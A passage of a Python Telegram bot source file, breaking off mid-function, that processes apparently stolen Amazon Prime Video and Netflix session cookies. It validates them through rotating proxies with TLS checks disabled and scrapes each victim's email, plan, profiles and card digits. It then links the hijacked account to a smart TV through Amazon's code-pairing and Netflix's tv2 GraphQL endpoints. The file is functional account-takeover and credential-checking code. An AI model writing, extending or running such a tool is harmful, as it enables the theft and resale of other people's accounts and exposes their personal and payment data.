#!/usr/bin/env python3
# main.py — cbgram x cbcrypto dual-vault bot
# PrimeVideo + Netflix | MTProto speed | rar/zip/txt | animation | netscape output

import os, sys, re, json, time, asyncio, random, zipfile, shutil, signal, logging
import hashlib, uuid, subprocess, importlib, warnings, ssl
from pathlib import Path
from dataclasses import dataclass
from collections import Counter
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor, as_completed, wait, FIRST_COMPLETED
from urllib.parse import urlparse, parse_qs, unquote

warnings.filterwarnings("ignore")
logging.basicConfig(level=logging.INFO,
                    format="%(asctime)s [%(levelname)s] %(message)s")
log = logging.getLogger("axiom")
for noisy in ("httpx", "httpcore", "urllib3", "cbgram", "cbcrypto"):
    logging.getLogger(noisy).setLevel(logging.WARNING)


# ===========================================================================
# BOOTSTRAP — auto-install
# ===========================================================================
def _pip_install(pkgs):
    for flags in ([], ["--break-system-packages"], ["--user"],
                  ["--break-system-packages", "--user"]):
        try:
            if subprocess.run(
                [sys.executable, "-m", "pip", "install", "-q",
                 "--disable-pip-version-check", *pkgs, *flags],
                capture_output=True, timeout=240).returncode == 0:
                return True
        except Exception: pass
    return False

_reqs = {"cbgram": "cbgram", "cbcrypto": "cbcrypto",
         "rarfile": "rarfile", "httpx": "httpx"}
_missing = []
for mod, pkg in _reqs.items():
    try: importlib.import_module(mod)
    except ImportError: _missing.append(pkg)
if _missing:
    log.info(f"bootstrap installing: {_missing}")
    if not _pip_install(_missing):
        log.warning("some installs failed — running with what we have")

try:
    from cbgram import Client, filters
    from cbgram.types import (Message, CallbackQuery, InlineKeyboardMarkup,
                              InlineKeyboardButton, BotCommand)
    from cbgram.enums import ParseMode
    HAS_CBGRAM = True
except ImportError as e:
    print(f"[FATAL] cbgram not available: {e}")
    print("  pip install cbgram cbcrypto")
    sys.exit(1)

try: import rarfile; HAS_RARFILE = True
except ImportError: rarfile = None; HAS_RARFILE = False

try: import httpx; HAS_HTTPX = True
except ImportError: httpx = None; HAS_HTTPX = False


# ===========================================================================
# CONFIG
# ===========================================================================
BOT_TOKEN = os.getenv("BOT_TOKEN", "").strip()
API_ID    = int(os.getenv("API_ID", "0") or 0)
API_HASH  = os.getenv("API_HASH", "").strip()

# access control
PRIVILEGED_IDS = {7354571852, 6842531715}
def is_privileged(uid):
    try: return int(uid) in PRIVILEGED_IDS
    except: return False

# paths
VAULT_AMZN = Path("vault/cookie/amzn")
VAULT_NFLX = Path("vault/cookie/nflx")
UPLOAD_DIR = Path("uploads")
HITS_DIR   = Path("hits")
STATE_DIR  = Path(".state")
PROXY_FILE = "proxy.txt"

for d in (VAULT_AMZN, VAULT_NFLX, UPLOAD_DIR, HITS_DIR, STATE_DIR):
    d.mkdir(parents=True, exist_ok=True)

# tuned for 3 cores / 6GB RAM / 12GB disk
CHECK_WORKERS = 24        # 24 threads, safe for 3-core
CACHE_TTL     = 300       # 5 min
MAX_UPLOAD_MB = 150       # MTProto can do more but keep sane
TIMEOUT_VALID = 8
TIMEOUT_ACT   = 10

AMZ_CBL_URL       = "https://www.amazon.com/a/code"
NF_MEMBERSHIP_URL = "https://www.netflix.com/account/membership"
NF_TV2_URL        = "https://www.netflix.com/tv2"
NF_GRAPHQL_URL    = "https://www.netflix.com/graphql"
NF_TOKEN_URL      = "https://ios.prod.ftl.netflix.com/iosui/user/15.48"

PV_BROWSER_UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                 "(KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36")
NF_BROWSER_UA = ("Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 "
                 "(KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36")

DEF_HDRS = {"User-Agent": PV_BROWSER_UA, "Accept-Language": "en-US,en;q=0.9",
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"}
NF_HDRS  = {"user-agent": NF_BROWSER_UA, "accept-language": "en-US,en;q=0.9",
            "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"}

SESSION_KEYS = ("session-token", "sessionId", "session-id", "at-main", "at-main-av")
NF_REQUIRED  = ("NetflixId",)
NF_OPTIONAL  = ("SecureNetflixId", "nfvdid", "OptanonConsent")
NF_ALL_NAMES = set(NF_REQUIRED + NF_OPTIONAL)
NF_CANONICAL = {n.lower(): n for n in NF_ALL_NAMES}

NFTOKEN_PARAMS = {
    "appVersion": "15.48.1",
    "config": '{"gamesInTrailersEnabled":"false","isTrailersEvidenceEnabled":"false","cdsMyListSortEnabled":"true","kidsBillboardEnabled":"true","addHorizontalBoxArtToVideoSummariesEnabled":"false","skOverlayTestEnabled":"false","homeFeedTestTVMovieListsEnabled":"false","baselineOnIpadEnabled":"true","trailersVideoIdLoggingFixEnabled":"true","postPlayPreviewsEnabled":"false","bypassContextualAssetsEnabled":"false","roarEnabled":"false","useSeason1AltLabelEnabled":"false","disableCDSSearchPaginationSectionKinds":["searchVideoCarousel"],"cdsSearchHorizontalPaginationEnabled":"true","searchPreQueryGamesEnabled":"true","kidsMyListEnabled":"true","billboardEnabled":"true","useCDSGalleryEnabled":"true","contentWarningEnabled":"true","videosInPopularGamesEnabled":"true","avifFormatEnabled":"false","sharksEnabled":"true"}',
    "device_type": "NFAPPL-02-", "esn": "NFAPPL-02-IPHONE8%3D1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "idiom": "phone", "iosVersion": "15.8.5", "isTablet": "false", "languages": "en-US", "locale": "en-US",
    "maxDeviceWidth": "375", "model": "saget", "modelType": "IPHONE8-1", "odpAware": "true",
    "path": '["account","token","default"]', "pathFormat": "graph", "pixelDensity": "2.0",
    "progressive": "false", "responseFormat": "json",
}
NFTOKEN_HEADERS = {
    "User-Agent": "Argo/15.48.1 (iPhone; iOS 15.8.5; Scale/2.00)",
    "x-netflix.request.attempt": "1", "x-netflix.request.client.user.guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.context.profile-guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.request.routing": '{"path":"/nq/mobile/nqios/~15.48.0/user","control_tag":"iosui_argo"}',
    "x-netflix.context.app-version": "15.48.1", "x-netflix.argo.translated": "true",
    "x-netflix.context.form-factor": "phone", "x-netflix.context.sdk-version": "2012.4",
    "x-netflix.client.appversion": "15.48.1", "x-netflix.context.max-device-width": "375",
    "x-netflix.context.ab-tests": "", "x-netflix.tracing.cl.useractionid": "4DC655F2-9C3C-4343-8229-CA1B003C3053",
    "x-netflix.client.type": "argo",
    "x-netflix.client.ftl.esn": "NFAPPL-02-IPHONE8=1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "x-netflix.context.locales": "en-US", "x-netflix.context.top-level-uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.client.iosversion": "15.8.5", "accept-language": "en-US;q=1",
    "x-netflix.argo.abtests": "", "x-netflix.context.os-version": "15.8.5",
    "x-netflix.request.client.context": '{"appState":"foreground"}',
    "x-netflix.context.ui-flavor": "argo", "x-netflix.argo.nfnsm": "9",
    "x-netflix.context.pixel-density": "2.0",
    "x-netflix.request.toplevel.uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.request.client.timezoneid": "Asia/Ho_Chi_Minh",
}

STATS = {"logins": 0, "ok": 0, "fail": 0, "bad_code": 0,
         "checks": 0, "hits": 0,
         "started_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S")}

_DET_CACHE: dict = {}
_VAULT_CACHE = {"amzn": {"ts": 0.0, "items": []}, "nflx": {"ts": 0.0, "items": []}}
_USER_NAMES: dict = {}


# ===========================================================================
# HTTP client (httpx optional, stdlib fallback)
# ===========================================================================
_SSL_CTX = ssl.create_default_context()
_SSL_CTX.check_hostname = False
_SSL_CTX.verify_mode = ssl.CERT_NONE

_HTTPX_CLIENT = None
if HAS_HTTPX and httpx:
    try:
        _HTTPX_CLIENT = httpx.Client(verify=False, http2=True,
            timeout=httpx.Timeout(8.0, connect=4.0, read=8.0),
            limits=httpx.Limits(max_connections=80, max_keepalive_connections=40),
            follow_redirects=False)
    except Exception:
        try:
            _HTTPX_CLIENT = httpx.Client(verify=False,
                timeout=httpx.Timeout(8.0, connect=4.0, read=8.0),
                limits=httpx.Limits(max_connections=80, max_keepalive_connections=40),
                follow_redirects=False)
        except Exception: pass


# --- ORIGINAL AMZN HELPERS (unchanged logic) ---
def parse_proxy_line(line):
    line = line.strip()
    if not line or line.startswith("#"): return None
    line = re.sub(r"^([a-zA-Z][a-zA-Z0-9+.-]*):/+", r"\1://", line)
    line = re.sub(r"\s+", " ", line).strip()
    m = re.match(
        r"^(?P<scheme>https?|socks5h?|socks4a?)://"
        r"(?:(?P<user>[^:@\s]+):(?P<password>[^@\s]+)@)?"
        r"(?P<host>\[[^\]]+\]|[^:\s]+):(?P<port>\d+)$", line, re.I)
    if m:
        d = m.groupdict(); host = d["host"].strip("[]")
        url = (f"{d['scheme']}://{d['user']}:{d['password']}@{host}:{d['port']}"
               if d.get("user") else f"{d['scheme']}://{host}:{d['port']}")
        return {"http": url, "https": url}
    m = re.match(r"^(?P<user>[^:@\s]+):(?P<password>[^@\s]+)@(?P<host>[^:\s]+):(?P<port>\d+)$", line)
    if m:
        d = m.groupdict()
        u = f"http://{d['user']}:{d['password']}@{d['host']}:{d['port']}"
        return {"http": u, "https": u}
    m = re.match(r"^(?P<host>[^:\s]+):(?P<port>\d+)$", line)
    if m:
        u = f"http://{m.group('host')}:{m.group('port')}"
        return {"http": u, "https": u}
    return None

def load_proxies():
    out = []
    if os.path.exists(PROXY_FILE):
        try:
            with open(PROXY_FILE, "r", encoding="utf-8") as f:
                for line in f:
                    p = parse_proxy_line(line)
                    if p and not p["http"].startswith("socks"): out.append(p)
        except OSError: pass
    return out

_PROXIES = []
def _proxies():
    global _PROXIES
    if not _PROXIES: _PROXIES = load_proxies()
    return _PROXIES


# ===========================================================================
# Netscape-only output + cookie parsers
# ===========================================================================
def _json_to_cookie_list(data):
    if data is None: return []
    if isinstance(data, str):
        try: data = json.loads(data)
        except Exception: return []
    if isinstance(data, dict):
        if "cookies" in data and isinstance(data["cookies"], (list, dict)):
            return _json_to_cookie_list(data["cookies"])
        if "items" in data and isinstance(data["items"], (list, dict)):
            return _json_to_cookie_list(data["items"])
        out = []
        for k, v in data.items():
            if isinstance(v, str): out.append({"name": k, "value": v})
            elif isinstance(v, dict) and "value" in v:
                it = dict(v); it.setdefault("name", k); out.append(it)
        return out
    if isinstance(data, list):
        return [c for c in data if isinstance(c, dict) and c.get("name") and c.get("value") is not None]
    return []


def _to_netscape(entries, default_domain=".amazon.com"):
    """Pure Netscape format output."""
    lines = ["# Netscape HTTP Cookie File"]
    for c in entries:
        name = c.get("name", ""); value = c.get("value", "")
        if not name: continue
        dom = c.get("domain") or default_domain
        pfx = "#HttpOnly_" if c.get("httpOnly") and not dom.startswith("#HttpOnly_") else ""
        try: exp = int(c.get("expirationDate") or c.get("expires") or 0)
        except Exception: exp = 0
        path = c.get("path") or "/"
        sec = "TRUE" if c.get("secure") else "FALSE"
        lines.append(f"{pfx}{dom}\tTRUE\t{path}\t{sec}\t{exp}\t{name}\t{value}")
    return "\n".join(lines)


def normalize_to_netscape(raw_input):
    """ORIGINAL amzn script function — unchanged behavior."""
    if not raw_input: return ""
    s = raw_input.strip()
    if s[:1] in ("{", "["):
        try:
            arr = _json_to_cookie_list(json.loads(s))
            if arr:
                return _to_netscape(arr, default_domain=".amazon.com")
        except Exception: pass
    if "=" in s and "\t" not in s:
        return "# Netscape HTTP Cookie File\n" + "\n".join(
            f".amazon.com\tTRUE\t/\tFALSE\t0\t{p.split('=',1)[0].strip()}\t{p.split('=',1)[1].strip()}"
            for p in s.split(";") if "=" in p)
    lines = ["# Netscape HTTP Cookie File"]
    for line in s.splitlines():
        line = line.strip()
        if not line or (line.startswith("#") and not line.startswith("#HttpOnly_")): continue
        p = line.split("\t")
        if len(p) >= 7 and p[5].strip(): lines.append(line)
    return "\n".join(lines) if len(lines) > 1 else s


def parse_netscape_cookies(raw_cookie_text):
    ck = {}
    for line in (raw_cookie_text or "").splitlines():
        line = line.strip()
        if not line or (line.startswith("#") and not line.startswith("#HttpOnly_")): continue
        p = line.split("\t")
        if len(p) >= 7 and p[5].strip():
            ck[p[5].strip()] = "\t".join(p[6:]).strip().strip('"')
    return ck


def build_amazon_cookie_header(cookies_dict):
    pairs = []
    for k, v in cookies_dict.items():
        ak = re.sub(r"-main-av$", "-main", k)
        pairs.extend([f"{ak}={v}"] + ([f"{k}={v}"] if ak != k else []))
    return "; ".join(pairs)


def build_prime_cookie_header(cookies_dict):
    return "; ".join(f"{k}={v}" for k, v in cookies_dict.items())


def has_session(jar): return any(k in jar for k in SESSION_KEYS)


def sanitize(name): return re.sub(r"[^\w\-. ]", "_", str(name)).strip() or "unknown"


def _unique_path(dir_, stem, suffix):
    dir_.mkdir(parents=True, exist_ok=True)
    base = sanitize(stem) or "cookie"
    p = dir_ / f"{base}{suffix}"
    if not p.exists(): return p
    for _ in range(50):
        p = dir_ / f"{base}_{random.randint(0, 0xFFFFF):05X}{suffix}"
        if not p.exists(): return p
    return p


# ===========================================================================
# HTTP helper — httpx-first with stdlib fallback
# ===========================================================================
class _Resp:
    __slots__ = ("status_code", "headers", "content", "text", "url")
    def __init__(self, s, h, c, u):
        self.status_code = s; self.headers = h; self.content = c
        self.text = c.decode("utf-8", "replace") if c else ""
        self.url = u


def _get(url, headers=None, proxies=None, allow_redirects=False, timeout=8):
    hdrs = dict(headers or {})
    proxy_url = (proxies.get("https") or proxies.get("http")) if proxies else None
    if _HTTPX_CLIENT is not None and httpx:
        try:
            kw = {"follow_redirects": allow_redirects}
            if proxy_url and not proxy_url.startswith("socks"): kw["proxy"] = proxy_url
            r = _HTTPX_CLIENT.request("GET", url, headers=hdrs, timeout=timeout, **kw)
            return _Resp(r.status_code, dict(r.headers), r.content, str(r.url))
        except Exception: pass
    import urllib.request, urllib.error
    hs = [urllib.request.HTTPSHandler(context=_SSL_CTX)]
    if not allow_redirects:
        class _NR(urllib.request.HTTPRedirectHandler):
            def redirect_request(self, *a, **k): return None
        hs.append(_NR())
    if proxy_url and not proxy_url.startswith("socks"):
        hs.append(urllib.request.ProxyHandler({"http": proxy_url, "https": proxy_url}))
    opener = urllib.request.build_opener(*hs)
    try:
        req = urllib.request.Request(url, headers=hdrs, method="GET")
        with opener.open(req, timeout=timeout) as resp:
            content = resp.read()
            return _Resp(resp.status, dict(resp.headers), content,
                         resp.geturl() if hasattr(resp, "geturl") else url)
    except urllib.error.HTTPError as e:
        return _Resp(e.code, dict(e.headers) if e.headers else {}, e.read() if e.fp else b"",
                     e.geturl() if hasattr(e, "geturl") else url)


def _post(url, data=None, headers=None, proxies=None, allow_redirects=False, timeout=10):
    hdrs = dict(headers or {})
    proxy_url = (proxies.get("https") or proxies.get("http")) if proxies else None
    body = None
    if data is not None:
        if isinstance(data, dict):
            import urllib.parse as _u
            body = _u.urlencode(data).encode()
            hdrs.setdefault("Content-Type", "application/x-www-form-urlencoded")
        else: body = data if isinstance(data, bytes) else str(data).encode()
    if _HTTPX_CLIENT is not None and httpx:
        try:
            kw = {"follow_redirects": allow_redirects}
            if proxy_url and not proxy_url.startswith("socks"): kw["proxy"] = proxy_url
            r = _HTTPX_CLIENT.request("POST", url, headers=hdrs, content=body, timeout=timeout, **kw)
            return _Resp(r.status_code, dict(r.headers), r.content, str(r.url))
        except Exception: pass
    import urllib.request, urllib.error
    hs = [urllib.request.HTTPSHandler(context=_SSL_CTX)]
    if not allow_redirects:
        class _NR(urllib.request.HTTPRedirectHandler):
            def redirect_request(self, *a, **k): return None
        hs.append(_NR())
    if proxy_url and not proxy_url.startswith("socks"):
        hs.append(urllib.request.ProxyHandler({"http": proxy_url, "https": proxy_url}))
    opener = urllib.request.build_opener(*hs)
    try:
        req = urllib.request.Request(url, data=body, headers=hdrs, method="POST")
        with opener.open(req, timeout=timeout) as resp:
            return _Resp(resp.status, dict(resp.headers), resp.read(),
                         resp.geturl() if hasattr(resp, "geturl") else url)
    except urllib.error.HTTPError as e:
        return _Resp(e.code, dict(e.headers) if e.headers else {}, e.read() if e.fp else b"",
                     e.geturl() if hasattr(e, "geturl") else url)


# ===========================================================================
# AMZN — original logic preserved
# ===========================================================================
def validate_session(jar, proxy=None):
    if not any(k in jar for k in ("at-main", "at-main-av", "session-token")):
        return {"valid": False, "expired": True, "error": "Missing auth"}
    try:
        r = _get(AMZ_CBL_URL,
                 headers={**DEF_HDRS, "Cookie": build_amazon_cookie_header(jar)},
                 proxies=proxy, allow_redirects=False, timeout=TIMEOUT_VALID)
    except Exception as e:
        return {"valid": False, "expired": False, "error": str(e)[:80]}
    if r.status_code == 200 and ("cbl-input-code-form" in r.text or "cbl-registration-field" in r.text):
        return {"valid": True, "expired": False}
    if r.status_code in (301, 302, 307) and "signin" in r.headers.get("Location", ""):
        return {"valid": False, "expired": True, "error": "Expired"}
    return {"valid": False, "expired": False, "error": f"HTTP {r.status_code}"}


def fetch_subscription_details(jar, proxy=None):
    key = hash(frozenset(jar.items()))
    if key in _DET_CACHE: return _DET_CACHE[key]
    lc = jar.get("lc-main-av") or jar.get("lc-main") or "en_US"
    info = {"valid": False, "plan": "Prime Video",
            "country": lc.split("_")[-1].upper() if "_" in lc else "US",
            "account_name": None, "is_subscribed": False,
            "subscription_id": None, "payment_method": None, "profiles": None}
    try:
        r = _get("https://www.primevideo.com/settings/your-account",
                 headers={**DEF_HDRS, "Cookie": build_prime_cookie_header(jar)},
                 proxies=proxy, allow_redirects=False, timeout=TIMEOUT_VALID)
        if r.status_code in (301, 302, 303, 307, 308) and "/region/" in r.headers.get("Location", ""):
            loc = r.headers["Location"]
            r = _get(loc if loc.startswith("http") else f"https://www.primevideo.com{loc}",
                     headers={**DEF_HDRS, "Cookie": build_prime_cookie_header(jar)},
                     proxies=proxy, allow_redirects=False, timeout=TIMEOUT_VALID)
        if r.status_code == 200:
            t = r.text; info["valid"] = True
            c_m = re.search(r'"recordTerritory":\s*"([^"]+)"', t)
            p_m = re.search(r'"header":\s*\{\s*"title":\s*\{[^}]*"string":\s*"([^"]+)"', t)
            s_m = re.search(r'subscriptionId=([A-Z0-9]+)', t)
            if c_m: info["country"] = c_m.group(1).upper()
            if s_m: info["subscription_id"] = s_m.group(1)
            info["plan"] = p_m.group(1) if p_m else (
                "Amazon Prime" if "Amazon Prime" in t else "Prime Video")
            card_m = re.search(r'"paymentMethodNumber":\s*\{\s*"prefix":\s*"([^"]*)",\s*"lastDigits":\s*"([^"]*)"\s*\}', t)
            hdr_m = re.search(r'"paymentMethodHeader":\s*"([^"]+)"', t)
            if card_m:
                info["payment_method"] = f"{hdr_m.group(1) if hdr_m else 'Card'} - {card_m.group(2)}"
            profs = re.findall(r'"profileName":\s*"([^"]+)"', t)
            if profs: info["profiles"] = ", ".join(dict.fromkeys(profs))
            nm = re.search(r'"customerName":\s*"([^"]+)"', t)
            if nm: info["account_name"] = nm.group(1).strip()
            info["is_subscribed"] = bool(info["subscription_id"] or info["payment_method"])
        else:
            info["valid"] = True
    except Exception: pass
    _DET_CACHE[key] = info
    return info


def pair_smart_tv(jar, tv_code, proxy=None):
    code = re.sub(r"[^A-Za-z0-9]", "", tv_code or "").upper().strip()
    if len(code) != 6: return {"success": False, "error": "Invalid code format"}
    hdrs = {**DEF_HDRS, "Cookie": build_amazon_cookie_header(jar)}
    try:
        r = _get(AMZ_CBL_URL, headers=hdrs, proxies=proxy, allow_redirects=False, timeout=TIMEOUT_ACT)
    except Exception as e:
        return {"success": False, "error": f"reach: {e}"}
    if r.status_code != 200: return {"success": False, "error": f"HTTP {r.status_code}"}
    csrf = re.search(r"name=['\"]csrfToken['\"][^>]*value=['\"]([^'\"]+)['\"]", r.text, re.I)
    if not csrf: return {"success": False, "error": "CSRF"}
    lang = re.search(r"name=['\"]language['\"][^>]*value=['\"]([^'\"]+)['\"]", r.text, re.I)
    ph = {**hdrs, "Content-Type": "application/x-www-form-urlencoded",
          "Origin": "https://www.amazon.com", "Referer": AMZ_CBL_URL}
    try:
        pr = _post(AMZ_CBL_URL,
                   data={"csrfToken": csrf.group(1), "cbl-code": code,
                         "language": lang.group(1) if lang else "en_US"},
                   headers=ph, proxies=proxy, allow_redirects=False, timeout=TIMEOUT_ACT)
    except Exception as e:
        return {"success": False, "error": f"POST: {e}"}
    loc = pr.headers.get("Location", "")
    st = parse_qs(urlparse(loc).query).get("cbl-status", [""])[0]
    if any(k in loc or k in st for k in ("success", "successfully_authorized")):
        return {"success": True, "device": "Smart TV"}
    if "/a/code/info" in loc:
        try:
            iu = loc if loc.startswith("http") else f"https://www.amazon.com{loc}"
            ir = _get(iu, headers=hdrs, proxies=proxy, allow_redirects=True, timeout=TIMEOUT_ACT)
            ac = (re.search(r'name=[\'"]csrfToken[\'"]\s+value=[\'"]([^\'"]+)[\'"]', ir.text, re.I) or csrf).group(1)
            ar = _post("https://www.amazon.com/a/code/info/approve",
                       data={"cbl-code": code, "csrfToken": ac},
                       headers={**ph, "Referer": iu}, proxies=proxy,
                       allow_redirects=False, timeout=TIMEOUT_ACT)
            aloc = ar.headers.get("Location", "")
            ast = parse_qs(urlparse(aloc).query).get("cbl-status", [""])[0]
            if any(k in aloc or k in ast for k in ("success", "successfully_authorized")) or ar.status_code == 200:
                return {"success": True, "device": "Smart TV"}
            return {"success": False, "error": f"Rejected: {ast or aloc}"}
        except Exception as e:
            return {"success": False, "error": f"approve: {e}"}
    if "invalid_code" in st or "invalid_code" in loc:
        return {"success": False, "error": "Invalid or expired TV code"}
    return {"success": False, "error": "Unknown"}


# ===========================================================================
# NETFLIX helpers
# ===========================================================================
def nf_canonicalize(n): return NF_CANONICAL.get(str(n or "").strip().lower(), str(n or "").strip())
def nf_is_cookie(d, n): return nf_canonicalize(n) in NF_ALL_NAMES or "netflix." in str(d or "").lower()

def nf_extract_netscape(raw):
    out = []
    for line in raw.splitlines():
        if line.startswith("#HttpOnly_"): line = line[len("#HttpOnly_"):]
        p = line.split("\t")
        if len(p) < 7: p = re.split(r"\s+", line, maxsplit=6)
        if len(p) < 7: continue
        if p[1].upper() not in ("TRUE", "FALSE"): continue
        if p[3].upper() not in ("TRUE", "FALSE"): continue
        if not re.match(r"^-?\d+(?:\.\d+)?$", p[4].strip()): continue
        n = nf_canonicalize(p[5])
        if not nf_is_cookie(p[0], n): continue
        out.append({"name": n, "value": p[6]})
    return out

def nf_extract_json(raw):
    try: data = json.loads(raw)
    except Exception: return []
    out = []
    for c in _json_to_cookie_list(data):
        n = nf_canonicalize(c.get("name", ""))
        if not nf_is_cookie(c.get("domain", ""), n): continue
        out.append({"name": n, "value": c.get("value", "")})
    return out

def nf_extract_raw(raw):
    pat = re.compile(
        r"(?:['\"])?(?P<name>" + "|".join(sorted(NF_ALL_NAMES, key=len, reverse=True)) +
        r")(?:['\"])?\s*(?:=|:)\s*(?P<value>\"[^\"]*\"|'[^']*'|[^;\s]+)", re.I)
    out = []
    for m in pat.finditer(raw):
        n = nf_canonicalize(m.group("name")); v = m.group("value")
        if len(v) >= 2 and v[0] == v[-1] and v[0] in {"'", '"'}: v = v[1:-1]
        else: v = v.rstrip(",")
        out.append({"name": n, "value": v})
    return out

def nf_extract_dict(raw):
    for ex in (nf_extract_json, nf_extract_netscape, nf_extract_raw):
        e = ex(raw)
        if e: break
    else: return None
    ck = {}
    for x in e:
        if x["name"] not in ck: ck[x["name"]] = x["value"]
    return ck if "NetflixId" in ck else None


def nf_to_netscape(ck):
    """Take cookie dict → pure Netscape format."""
    entries = []
    for k, v in ck.items():
        entries.append({"name": k, "value": v, "domain": ".netflix.com",
                        "path": "/", "secure": True, "httpOnly": True})
    return _to_netscape(entries, default_domain=".netflix.com")


def nf_get_nftoken(cookies, timeout=5):
    if not cookies.get("NetflixId"): return None
    hdrs = dict(NFTOKEN_HEADERS)
    hdrs["Cookie"] = f"NetflixId={cookies['NetflixId']}"
    url = NF_TOKEN_URL + "?" + _urlencode(NFTOKEN_PARAMS)
    try:
        r = _get(url, headers=hdrs, timeout=timeout)
        if r.status_code == 200:
            data = json.loads(r.text)
            return data.get("value", {}).get("account", {}).get("token", {}).get("default", {}).get("token")
    except Exception: pass
    return None


def _urlencode(d):
    import urllib.parse as _u
    return _u.urlencode(d)


def nf_check_account(cookies, timeout=TIMEOUT_VALID):
    if not cookies.get("NetflixId"): return None
    hdrs = dict(NF_HDRS)
    hdrs["cookie"] = "; ".join(f"{k}={v}" for k, v in cookies.items())
    try:
        r = _get(NF_MEMBERSHIP_URL, headers=hdrs, allow_redirects=True, timeout=timeout)
        if r.status_code != 200: return None
        if "/login" in r.url.lower() or "clearcookies" in r.url.lower(): return None
        m = re.search(r'"currentCountry"\s*:\s*"([^"]+)"', r.text)
        if not m: m = re.search(r'"countryOfSignup":\s*"([^"]+)"', r.text)
        if not m: return None
        plan = re.search(r'"localizedPlanName"\s*:\s*"([^"]+)"', r.text)
        email = re.search(r'"emailAddress"\s*:\s*"([^"]+)"', r.text)
        has_token = bool(nf_get_nftoken(cookies, timeout=4))
        return {
            "country": m.group(1),
            "plan": plan.group(1) if plan else None,
            "email": email.group(1) if email else None,
            "has_token": has_token,
        }
    except Exception: return None


def _nf_unescape(t):
    return (t.replace(r"\x2B", "+").replace(r"\x2F", "/")
             .replace(r"\x3D", "=").replace(r"\/", "/"))

def _nf_find_any(html, *names):
    hits = []
    for n in names:
        for pat in (rf'"{n}"\s*:\s*"([^"]+)"', rf'\\"{n}\\"\s*:\s*\\"([^"\\]+)\\"'):
            try:
                for m in re.finditer(pat, html):
                    hits.append((n, m.group(1), m.start()))
            except Exception: pass
    hits.sort(key=lambda x: x[2])
    return hits


def nf_activate_tv2(cookies, code, timeout=TIMEOUT_ACT):
    hdrs = {**NF_HDRS,
            "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "cookie": "; ".join(f"{k}={v}" for k, v in cookies.items())}
    try:
        r = _get(NF_TV2_URL, headers=hdrs, allow_redirects=True, timeout=timeout)
    except Exception as e:
        return {"success": False, "error": f"tv2: {e}"}
    if r.status_code != 200:
        return {"success": False, "error": f"tv2 HTTP {r.status_code}"}
    updates = _nf_find_any(r.text, "requestScreenUpdate_serverScreenUpdate", "serverScreenUpdate")
    states  = _nf_find_any(r.text, "serverState")
    if not updates or not states:
        return {"success": False, "error": "token extraction"}
    u_name, u_val, u_pos = updates[0]
    s_name, s_val, s_pos = min(states, key=lambda x: abs(x[2] - u_pos))
    payload = {
        "operationName": "CLCSScreenUpdate",
        "variables": {
            "format": "HTML", "imageFormat": "PNG", "locale": "en-EG",
            "serverScreenUpdate": _nf_unescape(u_val),
            "serverState": _nf_unescape(s_val),
            "inputFields": [{"name": "rendezvousCode", "value": {"stringValue": code}}],
        },
        "extensions": {"persistedQuery": {"id": "62465a62-45fa-4b41-ab09-8e377c3e4f01", "version": 102}},
    }
    gql = {
        "accept": "*/*", "content-type": "application/json",
        "origin": "https://www.netflix.com",
        "referer": f"https://www.netflix.com/tv2?serverState={_nf_unescape(s_val)}",
        "x-netflix.context.app-version": "vdb1dbfa6",
        "x-netflix.context.form-factor": "phone",
        "x-netflix.context.from-app": "false",
        "x-netflix.context.hawkins-version": "5.32.0",
        "x-netflix.context.is-android-stub-app": "false",
        "x-netflix.context.is-android-webview": "false",
        "x-netflix.context.is-consumption-only": "false",
        "x-netflix.context.is-inapp-browser": "false",
        "x-netflix.context.is-ios-webview": "false",
        "x-netflix.context.locales": "en-eg",
        "x-netflix.context.operation-name": "CLCSScreenUpdate",
        "x-netflix.context.ui-flavor": "akira",
        "x-netflix.request.attempt": "1",
        "x-netflix.request.clcs.bucket": "high",
        "x-netflix.request.client.context": json.dumps(
            {"appView": "rendezvousCodeEntry", "action": "Submitted", "appstate": "foreground"}),
        "x-netflix.request.id": uuid.uuid4().hex,
        "x-netflix.request.toplevel.uuid": str(uuid.uuid4()),
        "cookie": "; ".join(f"{k}={v}" for k, v in cookies.items()),
    }
    try:
        r = _post(NF_GRAPHQL_URL, data=json.dumps(payload), headers=gql, timeout=timeout)
    except Exception as e:
        return {"success": False, "error": f"graphql: {e}"}
    try: body = json.loads(r.text)
    except Exception: body = {}
    result = (body.get("data") or {}).get("result") or {}
    screen = result.get("screen") or {}
    typename = (result.get("__typename") or "").lower()
    view = (screen.get("loggingViewName") or "").lower()
    if "approved" in view or "success" in view: return {"success": True}
    if view == "rendezvouscodeentry": return {"success": False, "error": "Invalid or expired TV code"}
    if "screenupdateeffect" in typename: return {"success": True}
    return {"success": False, "error": f"unclear ({view or typename or 'empty'})"}


# ===========================================================================
# Per-cookie checks
# ===========================================================================
def _check_amzn(path):
    try: raw = path.read_text(encoding="utf-8", errors="replace")
    except Exception as e: return {"file": path.name, "kind": "amzn", "status": "ERR", "error": str(e)[:60]}
    jar = parse_netscape_cookies(normalize_to_netscape(raw))
    if not has_session(jar):
        return {"file": path.name, "kind": "amzn", "status": "DEAD", "error": "no session"}
    chk = validate_session(jar)
    if not chk.get("valid"):
        return {"file": path.name, "kind": "amzn", "status": "DEAD",
                "error": (chk.get("error") or "invalid")[:60]}
    det = fetch_subscription_details(jar)
    paid = bool(det.get("is_subscribed"))
    ns_raw = normalize_to_netscape(raw)
    return {
        "file": path.name, "kind": "amzn",
